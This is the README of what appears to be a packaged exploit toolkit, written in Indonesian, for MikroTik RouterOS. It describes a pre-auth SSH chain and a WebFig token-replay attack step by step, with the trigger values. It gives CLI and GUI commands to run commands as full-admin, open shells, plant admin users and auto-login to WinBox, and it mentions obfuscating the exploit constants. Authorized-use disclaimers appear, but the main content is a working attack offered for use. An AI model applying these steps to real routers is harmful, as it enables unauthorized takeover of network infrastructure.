# MikroTrick Termux — RouterOS Pre-Auth Bypass Toolkit (GUI + CLI)

Toolkit pengujian keamanan untuk **MikroTik RouterOS**: membuka console full-admin tanpa username/password lewat rantai SSH lama (CVE-2026-67279 + CVE-2026-86060) dan **WebFig session-token replay** (CVE-2026-89035) yang masih bekerja di **RouterOS 7.24.8 / 7.25 / 7.25.3**. Tersedia sebagai **web GUI lokal** (cocok untuk Termux/Android), **desktop GUI PyQt6** (Linux/Windows), dan **CLI**.

> **Hanya untuk pengujian yang sah** — router milik sendiri atau yang sudah mendapat izin tertulis. Tool ini tidak berafiliasi dengan MikroTik.

![Web GUI](mikrotrick-web.png)

## Daftar isi

- [Cara kerja / chain exploit](#cara-kerja--chain-exploit)
- [Fitur](#fitur)
- [Instalasi](#instalasi)
- [Menjalankan GUI](#menjalankan-gui)
- [CLI](#cli)
- [Detail fungsi setiap file](#detail-fungsi-setiap-file)
- [Aksi mana yang menulis config router](#aksi-mana-yang-menulis-config-router)
- [Build & packaging](#build--packaging)
- [Struktur folder](#struktur-folder)
- [Troubleshooting](#troubleshooting)
- [Catatan keamanan](#catatan-keamanan)

## Cara kerja / chain exploit

### 1. SSH chain — CVE-2026-67279 + CVE-2026-86060

Dipakai untuk RouterOS lama yang belum dipatch (teruji live di **RouterOS 7.12.1**, hEX RB750Gr3):

1. `USERAUTH` dengan username `-2` dan password dummy ditolak, tetapi sesi tetap *pending* di state server.
2. Client-requested rekey sebelum login membuang auth gate (CVE-2026-67279).
3. Session channel bisa dibuka tanpa `USERAUTH_SUCCESS`; RouterOS menjalankan login helper dengan pending username `-2`.
4. Login helper membaca frame identity/policy dari fd 2 / PTY (CVE-2026-86060). Frame `0\0` + `4294967295\0` + 2× VEOF menghasilkan console **full-admin**.

Status uji: RouterOS **7.12.1** vulnerable; RouterOS **7.24.8 / 7.25 / 7.25.3** sudah patched untuk jalur SSH ini.

### 2. WebFig token replay — CVE-2026-89035

Masih hidup di RouterOS baru walau advisory menyebut fix sampai 7.24.5:

1. Login WebFig mengembalikan token `s2d` (32 hex) yang tidak diikat ke channel ECDH.
2. Token dikirim ulang sebagai `{s2d: token}` pada handshake X25519 baru → server percaya sesi itu sebagai pemilik token (policy full admin `uff000b=655358`).
3. Dari sesi replay bisa membaca identity/user, plant user full-admin sementara, verifikasi login WinBox, lalu cleanup lewat token yang sama.

Status uji WebFig replay: **berhasil di 7.24.8, 7.25, 7.25.3** (live hEX 7.24.8 + CHR 7.24.8/7.25/7.25.3). Token tetap valid setelah koneksi login ditutup **tanpa logout**; logout eksplisit meng-invalidasi token.

### 3. WebFig `/jsproxy` probe — CVE-2026-84411 attack surface

Probe ringan dan read-only untuk melihat apakah endpoint `/jsproxy` WebFig merespons (GET `/`, GET `/jsproxy`, handshake X25519). Tidak mengirim payload crash dan tidak mengubah config.

## Fitur

- Target host, port SSH / WebFig / WinBox, timeout, dan izin IP publik (default menolak IP publik).
- **Audit read-only**: `detect`, `report`, `webfig`.
- **WebFig token replay**: capture token via password atau pakai `--token`; opsi plant user full-admin, cleanup, verifikasi WinBox, dan buka WinBox.
- **Command**: jalankan satu perintah RouterOS sebagai full-admin tanpa kredensial (SSH chain) atau console interaktif.
- **User & WinBox**: `plant`, `cleanup`, `open` (auto-login WinBox dengan user sementara).
- **GUI web lokal** tanpa PyQt6 untuk Termux/Android maupun desktop.
- **Desktop GUI PyQt6** untuk Linux/Windows, dengan fallback otomatis ke web GUI jika PyQt6 tidak ada.
- Log berwarna/real-time, tombol Clear, status pill, progress bar, aksi berjalan di thread terpisah (UI tidak freeze).
- Guard build terkompilasi: notice AI, obfuscation konstanta XOR, dan gate lisensi Ed25519 (source publik tetap jalan tanpa `license.key`).

## Instalasi

### Termux (Android)

Cara paling stabil: pakai paket native Termux yang sudah prebuilt untuk `cryptography`, `bcrypt`, dan `PyNaCl` supaya `pip` tidak perlu mengompilasi Rust/C dari source.

```bash
pkg update && pkg upgrade -y
pkg install -y python python-pip git
pkg install -y python-cryptography python-bcrypt python-pynacl
git clone https://github.com/jasafix/routeros-scanning.git
cd routeros-scanning
python -m pip install -r requirements-termux.txt
./mikrotrick-termux.sh
```

Atau langsung dari folder project:

```bash
python -m pip install -r requirements-termux.txt
python3 mikrotrick_gui.py --web
```

Web GUI berjalan di `http://127.0.0.1:8765/` dan otomatis dibuka lewat `termux-open-url` / browser. Hentikan dengan `Ctrl+C`.

Kalau tetap perlu build dari source (misalnya tanpa paket native di atas), jangan pakai `rustup` di Termux — gunakan paket Termux:

```bash
pkg install python python-pip rust clang openssl libffi libsodium binutils pkg-config
SODIUM_INSTALL=system python -m pip install pynacl
python -m pip install -r requirements-termux.txt
```

Jika masih error, kirim output lengkap perintah `pip install -r requirements-termux.txt` beserta hasil `python --version` dan `pip --version`.

Shortcut Termux:Widget:

```bash
mkdir -p ~/.shortcuts
ln -sf "$PWD/mikrotrick-termux.sh" ~/.shortcuts/mikrotrick.sh
```

### Desktop Linux / Windows (dari source)

```bash
pip install -r requirements-mikrotrick.txt   # PyQt6 + paramiko + cryptography
python3 mikrotrick_gui.py                    # desktop PyQt6; fallback ke web jika PyQt6 tidak ada
python3 mikrotrick_gui.py --web              # paksa web GUI
```

Di Windows: `pip install -r requirements-mikrotrick.txt` lalu `py mikrotrick_gui.py`.

### Dependency

| File | Isi | Kapan dipakai |
|---|---|---|
| `requirements-termux.txt` | `paramiko`, `cryptography` | Termux / web GUI / CLI |
| `requirements-mikrotrick.txt` | `PyQt6`, `paramiko`, `cryptography` | Desktop GUI Linux/Windows |

## Menjalankan GUI

Semua mode GUI memakai launcher `mikrotrick_gui.py`:

```bash
python3 mikrotrick_gui.py                  # desktop PyQt6 (fallback otomatis ke web GUI)
python3 mikrotrick_gui.py --web            # paksa web GUI lokal
python3 mikrotrick_gui.py --web --port 9000
python3 mikrotrick_gui.py --web --no-open  # jangan buka browser otomatis
python3 mikrotrick_gui.py --version        # tampilkan versi + notice
python3 mikrotrick_gui.py --license path/ke/license.key
```

### Web GUI (`mikrotrick_web.py`)

- HTTP server lokal di `127.0.0.1` (mencoba port `8765`, lalu `8765..8774` jika bentrok).
- UI berisi kartu: target (host/port SSH, WebFig, WinBox, timeout, izin IP publik), audit pre-auth, WebFig token replay, jalankan command, user & WinBox, panel OUTPUT + Clear.
- Endpoint: `GET /` untuk halaman, `POST /api/run` dengan JSON `{action, ...params}` untuk menjalankan aksi; eksekusi diserialisasi dengan lock.
- Aksi yang tersedia: `detect`, `report`, `webfig`, `webfig-replay`, `webfig-cleanup`, `webfig-open`, `exec`, `plant`, `cleanup`, `open`.

### Desktop GUI (`mikrotrick_qt.py`)

- Jendela PyQt6 native dengan tema gelap, kartu target, kartu audit, WebFig replay, command, user & WinBox, log output, progress bar, tombol Clear/Save log, dan file picker untuk binary WinBox.
- Aksi dijalankan di `QThread` terpisah; tombol/input di-disable selama proses berjalan.
- Jika `import mikrotrick_qt` gagal (PyQt6 tidak terpasang), launcher otomatis menjalankan web GUI.

## CLI

Semua aksi CLI ada di `mikrotrick_bypass.py`:

```bash
python3 mikrotrick_bypass.py --host 192.168.1.5 [opsi global] <perintah>
```

### Opsi global

| Opsi | Default | Fungsi |
|---|---|---|
| `--host` | `192.168.1.5` | IP/hostname router target |
| `--ssh-port` | `22` | Port SSH |
| `--webfig-port` | `80` | Port HTTP WebFig |
| `--timeout` | `12.0` | Timeout per langkah (detik) |
| `--allow-public` | mati | Mengizinkan target IP publik (tanpa ini IP publik ditolak) |

### Perintah

| Perintah | Fungsi | Menulis config router? |
|---|---|---|
| `detect` | Tes diferensial aman CVE-2026-67279 (`control` vs `rekey`) | Tidak |
| `report` | `detect` + probe WebFig + `/system identity print` via SSH chain | Tidak |
| `webfig` | Probe ringan `/jsproxy` (attack surface CVE-2026-84411) | Tidak |
| `webfig-replay` | Replay token `s2d` (atau capture via password dulu) di sesi ECDH baru; opsional plant/cleanup/open | Tidak, kecuali `--plant`/`--cleanup`/`--open` |
| `exec <cmd>` | Jalankan satu perintah RouterOS sebagai full-admin via SSH chain | Tergantung command |
| `shell` | Console interaktif full-admin via SSH chain (POSIX/TTY) | Tergantung command |
| `plant` | Buat user full-admin sementara + opsional verifikasi login WinBox | Ya |
| `cleanup` | Hapus user sementara via SSH chain | Ya (hanya hapus user) |
| `open` | Plant user lalu launch native WinBox GUI dengan auto-login | Ya |

### Contoh perintah

```bash
# Audit read-only
python3 mikrotrick_bypass.py --host 192.168.1.5 detect
python3 mikrotrick_bypass.py --host 192.168.1.5 report
python3 mikrotrick_bypass.py --host 192.168.1.5 webfig

# Jalankan perintah sebagai full-admin (SSH chain)
python3 mikrotrick_bypass.py --host 192.168.1.5 exec "/system identity print"
python3 mikrotrick_bypass.py --host 192.168.1.5 exec "/user print"
python3 mikrotrick_bypass.py --host 192.168.1.5 shell

# User sementara + WinBox
python3 mikrotrick_bypass.py --host 192.168.1.5 plant --user bypass --password bypass
python3 mikrotrick_bypass.py --host 192.168.1.5 cleanup --user bypass
python3 mikrotrick_bypass.py --host 192.168.1.5 open --user bypass --password bypass --cleanup-after

# WebFig token replay (capture token dulu via password)
python3 mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --password 123
python3 mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --token <s2d> --plant --cleanup
python3 mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --token <s2d> --cleanup --new-user bypass
python3 mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --token <s2d> --plant --open --winbox-bin /path/WinBox
```

### Opsi subcommand penting

- `exec [command]` — default command `/system identity print`.
- `plant [--user bypass] [--password bypass] [--winbox/--no-winbox] [--winbox-port 8291] [--cleanup]` — membuat user `group=full` sementara; `--winbox` (default aktif) menguji login protokol WinBox; `--cleanup` langsung menghapus user setelah tes.
- `cleanup [--user bypass]` — hanya menghapus user sementara lewat chain; tidak mengembalikan password lama.
- `open [--user bypass] [--password bypass] [--winbox-port 8291] [--winbox-bin path] [--cleanup-after]` — binary WinBox dicari dari `--winbox-bin`, env `WINBOX_BIN`, `PATH` (`WinBox`/`winbox`), atau path default; `--cleanup-after` menunggu WinBox ditutup lalu cleanup.
- `webfig-replay`:
  - `--token <s2d>` — replay token yang sudah dicapture; atau `--password <pw>` (dan `--username admin`, `--password ''` untuk password kosong) untuk capture token dulu.
  - `--plant`, `--new-user webfigbypass`, `--new-password webfigbypass` — tambah user full-admin lewat sesi replay.
  - `--cleanup` — hapus user via token replay (bisa berdiri sendiri atau setelah `--plant`).
  - `--winbox/--no-winbox`, `--winbox-port`, `--open`, `--winbox-bin`, `--cleanup-after` — verifikasi/buka WinBox.
- Nama user/password dibatasi 1–32 karakter `[A-Za-z0-9_.@+-]` (mencegah injeksi perintah console).

## Detail fungsi setiap file

| File | Fungsi |
|---|---|
| `mikrotrick_bypass.py` | **Core exploit + CLI.** Implementasi SSH chain (CVE-2026-67279 + CVE-2026-86060), WebFig `/jsproxy` probe, protokol WebFig/CVE-2026-89035 (M2 framing, X25519/ECDH session, capture & replay token, list/remove/plant user), aksi `exec`/`shell`/`plant`/`cleanup`/`open`/`report`, dan parser CLI. |
| `mikrotrick_runner.py` | **Dispatcher aksi bersama.** Menjembatani GUI desktop/web ke fungsi-fungsi `mikrotrick_bypass.py` dengan parameter yang sama seperti CLI; menangkap output lewat callback `emit` dan menangani error. |
| `mikrotrick_gui.py` | **Launcher utama.** Parse argumen (`--web`, `--port`, `--no-open`, `--license`, `--version`), cek lisensi build terkompilasi via `mikrotrick_guard`, pilih desktop PyQt6 atau fallback web GUI. |
| `mikrotrick_web.py` | **Web GUI lokal.** Halaman HTML/CSS/JS single-file + `ThreadingHTTPServer` di `127.0.0.1`; endpoint `POST /api/run` memanggil `run_action`; auto-buka browser (`termux-open-url` di Termux, `webbrowser` di desktop); fallback port otomatis `8765..8774`. |
| `mikrotrick_qt.py` | **Desktop GUI PyQt6.** Jendela native dengan semua kartu aksi, validasi input, thread aksi (`ActionThread`), progress bar, log real-time, simpan log, dan file picker binary WinBox. |
| `mikrotrick_guard.py` | **Proteksi build.** Berisi `AI_NOTICE`, de-obfuscate konstanta exploit XOR (`deobf`), verifikasi lisensi Ed25519 offline (`verify_license_file`, `find_valid_license`), pembacaan HWID (`machine_id`), dan gate `require_license` yang hanya aktif pada build terkompilasi (PyInstaller/Nuitka); source publik berjalan tanpa `license.key`. |
| `mikrotrick-termux.sh` | Launcher Termux: resolve path script, `cd` ke folder tools, jalankan `python3 mikrotrick_gui.py --web`. Bisa di-symlink ke `~/.shortcuts/` untuk Termux:Widget. |
| `mikrotrick-gui-linux.sh` | Wrapper desktop Linux: memilih `TMPDIR` yang cukup ruang (karena build one-file PyInstaller mengekstrak Qt ke tmp), menyimpan log di `~/.cache/mikrotrick/gui.log`, otomatis pakai `dist/mikrotrick-gui` bila ada atau fallback ke source, dan menampilkan error via `xmessage`/`notify-send`. |
| `build_gui_linux.sh` | Build binary one-file Linux (`dist/mikrotrick-gui`) memakai venv `.build-venv`, install `requirements-mikrotrick.txt` + PyInstaller, lalu compile `mikrotrick_gui.py` dengan hidden import. |
| `build_gui_windows.ps1` | Build binary one-file Windows (`dist\MikroTrick-GUI.exe`) via PowerShell + PyInstaller, memakai `.build-venv-win`. |
| `requirements-termux.txt` | Dependency minimal Termux/web/CLI: `paramiko`, `cryptography`. |
| `requirements-mikrotrick.txt` | Dependency desktop GUI: `PyQt6`, `paramiko`, `cryptography`. |
| `mikrotrick-web.png`, `mikrotrick-gui.png`, `mikrotrick.png`, `mikrotrick.ico` | Screenshot web GUI, screenshot/ikon desktop GUI, ikon aplikasi. |

### Skrip bantu RouterDeck (verifikasi & screenshot)

File-file berikut berada di folder `tools/` dan merupakan skrip bantu untuk proyek **RouterDeck** (`winbox_client/` di direktori induk). Skrip ini **tidak bisa berdiri sendiri** di repo ini karena mengimpor `winbox_client` dari parent directory dan membaca `.router-test.env` di parent directory:

| File | Fungsi |
|---|---|
| `router_env.py` | Membaca `.router-test.env` (mendukung format `KEY=value` dan `key : value`, alias `router_host`/`ip`/`host`, `router_port`/`port`, `router_user`/`username`/`user`, `router_password`/`password`; default port 8291). |
| `live_check.py` | Uji end-to-end read-only ke router uji tanpa GUI: login WinBox, muat definisi/menu, baca interface, address, resource, dan terminal session. |
| `gui_check.py` | Menjalankan GUI RouterDeck headless (offscreen) terhadap router uji, menelusuri panel Dashboard/Routes/Interfaces/Addresses/terminal, dan menyimpan screenshot. |
| `sweep_panels.py` | Membangun dan merender semua panel dari cache definisi GUI terhadap `StubRouter` tanpa koneksi ke router; melaporkan panel gagal dan lebar kolom terbesar. |
| `verify_firewall.py` | Read-only: membandingkan tabel IPv4 filter yang dirender aplikasi dengan output console router sendiri. |
| `verify_routes.py` | Read-only: membandingkan tabel Routes (dan tabel terkait) yang dirender aplikasi dengan output console router. |

## Aksi mana yang menulis config router?

| Aksi | Read-only? | Keterangan |
|---|---|---|
| `detect` | Ya | Differential test CVE-2026-67279; tidak login, tidak kirim command. |
| `webfig` | Ya | Probe `/jsproxy` (GET `/`, GET `/jsproxy`, handshake). |
| `report` | Ya | `detect` + probe WebFig + baca `/system identity print`. |
| `webfig-replay` tanpa `--plant/--cleanup/--open` | Ya | Replay token + baca identity/user. |
| `webfig-replay --cleanup` | Ya (hapus user sementara) | Menghapus user via sesi replay. |
| `webfig-replay --plant` | Tidak | Menambah user full-admin sementara. |
| `exec` | Tergantung command | Command write (mis. `/user add`) mengubah config. |
| `shell` | Tergantung command | Console interaktif full-admin. |
| `plant` | Tidak | Menambah user full-admin sementara. |
| `cleanup` | Tidak (hapus user) | Hanya menghapus user sementara; password lama tidak dikembalikan. |
| `open` | Tidak | Plant user lalu launch WinBox auto-login. |

> **Penting:** `cleanup` hanya menghapus user sementara, **tidak** mengembalikan password lama atau perubahan config lain.

## Build & packaging

### Linux

```bash
./build_gui_linux.sh
# hasil: dist/mikrotrick-gui (one-file PyInstaller)
```

Jalankan lewat wrapper `./mikrotrick-gui-linux.sh` (memilih TMPDIR yang cukup ruang + log).

### Windows

```powershell
.\build_gui_windows.ps1
# hasil: dist\MikroTrick-GUI.exe
```

### Lisensi build terkompilasi

- Build terkompilasi (PyInstaller/Nuitka) memakai gate lisensi Ed25519 di `mikrotrick_guard.py`.
- File `license.key` dicari lewat `--license`, env `MIKROTRICK_LICENSE`, folder executable/script, cwd, `~/.config/mikrotrick/`, `~/.mikrotrick/`, `%APPDATA%\MikroTrick\`, atau `%LOCALAPPDATA%\MikroTrick\`.
- Source checkout publik berjalan **tanpa** `license.key`; tool issuer lisensi dan private key tidak disertakan di repo publik ini.

## Struktur folder

```text
.
├── README.md
├── mikrotrick_bypass.py       # core exploit + CLI
├── mikrotrick_runner.py       # dispatcher aksi GUI/CLI
├── mikrotrick_gui.py          # launcher GUI (desktop / web)
├── mikrotrick_qt.py           # desktop GUI PyQt6
├── mikrotrick_web.py          # web GUI lokal (Termux/desktop)
├── mikrotrick_guard.py        # notice, obfuscation, license gate
├── mikrotrick-termux.sh       # launcher Termux / Termux:Widget
├── mikrotrick-gui-linux.sh    # wrapper desktop Linux
├── build_gui_linux.sh         # build binary Linux
├── build_gui_windows.ps1      # build binary Windows
├── requirements-termux.txt
├── requirements-mikrotrick.txt
├── mikrotrick-web.png
├── mikrotrick-gui.png
├── mikrotrick.png
├── mikrotrick.ico
├── router_env.py              # helper RouterDeck (lihat catatan)
├── gui_check.py
├── live_check.py
├── sweep_panels.py
├── verify_firewall.py
└── verify_routes.py
```

## Troubleshooting

- **`pip: .../python3.12: bad interpreter: No such file or directory` setelah `pkg upgrade` di Termux**: Python sudah naik versi (mis. 3.12 → 3.14) tetapi skrip `pip` lama masih menunjuk interpreter lama. Jalankan `pkg update && pkg upgrade -y`, lalu `pkg install -y python python-pip` (atau `pkg reinstall -y python-pip`), `hash -r`, dan gunakan `python -m pip install -r requirements-termux.txt`.
- **`paramiko` tidak ada**: `pip install paramiko` (atau `pip install -r requirements-termux.txt`).
- **`cryptography`/`bcrypt`/`PyNaCl` gagal build di Termux**: install paket native dulu: `pkg install python-cryptography python-bcrypt python-pynacl`, lalu jalankan ulang `pip install -r requirements-termux.txt`. Jangan gunakan `rustup` di Termux; jika perlu compiler gunakan `pkg install rust clang openssl libffi libsodium binutils pkg-config`.
- **WebFig replay error `--token or --password is required`**: beri `--token <s2d>` atau `--password <pw>` untuk capture token dulu.
- **IP publik ditolak**: default hanya IP privat; tambahkan `--allow-public` atau centang **Izinkan IP publik** di GUI (hanya untuk target yang berizin).
- **Desktop Linux tidak muncul**: jalankan `mikrotrick-gui-linux.sh`, cek log `~/.cache/mikrotrick/gui.log`; wrapper memilih TMPDIR dengan ruang bebas ≥300 MB.
- **PyQt6 tidak terpasang**: GUI otomatis fallback ke web GUI; atau jalankan `python3 mikrotrick_gui.py --web`.
- **Binary WinBox tidak ditemukan saat `open`**: berikan `--winbox-bin /path/to/WinBox` atau set env `WINBOX_BIN`.

## Catatan keamanan

- Gunakan hanya pada router milik sendiri atau yang sudah diizinkan untuk diuji.
- Default tool menolak target IP publik; opsi `--allow-public` hanya untuk lab/uji yang sah.
- `cleanup` hanya menghapus user sementara; tidak mengembalikan password lama.
- Jangan pernah meng-commit `license.key`, private key lisensi, `.router-test.env`, atau kredensial router ke repo.
- Tool ini tidak berafiliasi dengan MikroTik; WinBox adalah merek MikroTik.
